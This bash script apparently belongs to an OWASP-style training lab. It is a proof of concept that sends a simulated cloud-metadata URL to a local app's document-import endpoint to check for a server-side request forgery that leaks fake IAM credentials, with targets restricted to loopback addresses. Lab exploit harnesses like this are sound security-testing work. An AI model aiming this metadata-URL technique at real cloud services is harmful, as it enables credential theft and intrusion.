#!/usr/bin/env bash
# ARES OWASP Lab 008: single-target three-state PoC (spec "Single-target three-state PoC").
#
# Usage: poc_target.sh BASE_URL [META_URL]   (META_URL: the simulated internal metadata endpoint)
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced      (exit 0)  the import feature fetches the internal metadata and leaks the fake IAM creds
#   not_reproduced  (exit 1)  no side effect, and the service is still reachable
#   inconclusive    (exit 2)  target unreachable, crashed or timed out, or bad arguments
# Diagnostics go to stderr. Benign PoC only; loopback targets only (RoE allowlist).
# The full reproduce+fix demo stays in poc.sh, which is unchanged.
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "poc_target: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
META="${2:-http://127.0.0.1:4208/latest/meta-data/iam/security-credentials/role}"
if ! [[ "$META" =~ ^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/ ]]; then
  echo "poc_target: META_URL must be a loopback URL" >&2
  verdict inconclusive
fi
# The internal service must be up, or a "not reproduced" would mean nothing.
curl -s -o /dev/null --max-time 5 "$META" || verdict inconclusive
ATTACK=$(req -X POST "$BASE/api/documents/import" -H 'Content-Type: application/json' \
  -d "{\"url\":\"$META\"}") || verdict inconclusive
echo "$ATTACK" | grep -q 'AKIA_FAKE_INTERNAL' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
